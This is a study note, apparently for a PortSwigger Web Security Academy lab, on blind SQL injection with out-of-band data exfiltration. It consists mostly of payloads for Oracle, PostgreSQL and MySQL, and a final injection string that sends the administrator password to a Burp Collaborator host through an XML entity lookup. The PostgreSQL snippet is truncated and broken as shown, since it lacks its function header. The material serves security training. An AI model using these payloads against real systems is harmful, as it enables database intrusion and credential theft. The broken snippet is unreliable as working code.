---
title: "SQL Injection Data Exfiltration via OOB String | PortSwigger"
description: >-
  SQL Injection Data Exfiltration via OOB String notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SQL Injection Data Exfiltration via OOB String

### Blind SQL Injection with Out-of-band Data Exfiltration

{% embed URL="https://portswigger.net/web-security/SQL-injection/blind/lab-out-of-band-data-exfiltration" %}

This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for the analytics and executes an SQL query containing the value of the submitted cookie. /
The SQL query is executed asynchronously and does not affect the application response. However, it is possible to trigger out-of-band interactions with an external domain. /
The database contains a separate table named `users`, with `username` and `password` columns. You need to exploit the blind SQL vulnerability to discover the `administrator` user password.

* Oracle

{% code overflow="wrap" %}
```sql
SELECT EXTRACTVALUE(
  xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT YOUR-QUERY-HERE)||'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),
  '/l')
FROM dual
```
{% endcode %}

* PostgresSQL

```sql
SELECT into p (SELECT YOUR-QUERY-HERE);
c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';
execute c;
END;
$$ language plpgsql security definer;
SELECT f();
```

* Mysql

```sql
SELECT YOUR-QUERY-HERE INTO OUTFILE '////BURP-COLLABORATOR-SUBDOMAIN/a'
```

Recover administrator password (`SELECT password FROM users WHERE username = 'administrator'`)

{% code overflow="wrap" %}
```sql
' union SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://'||(select password from users where username='administrator')||'.qnhdkeii23lhv8cats06caltuk0bo8cx.oastify.com/"> %25remote%3b]>'),'/l') FROM dual-- -
```
{% endcode %}
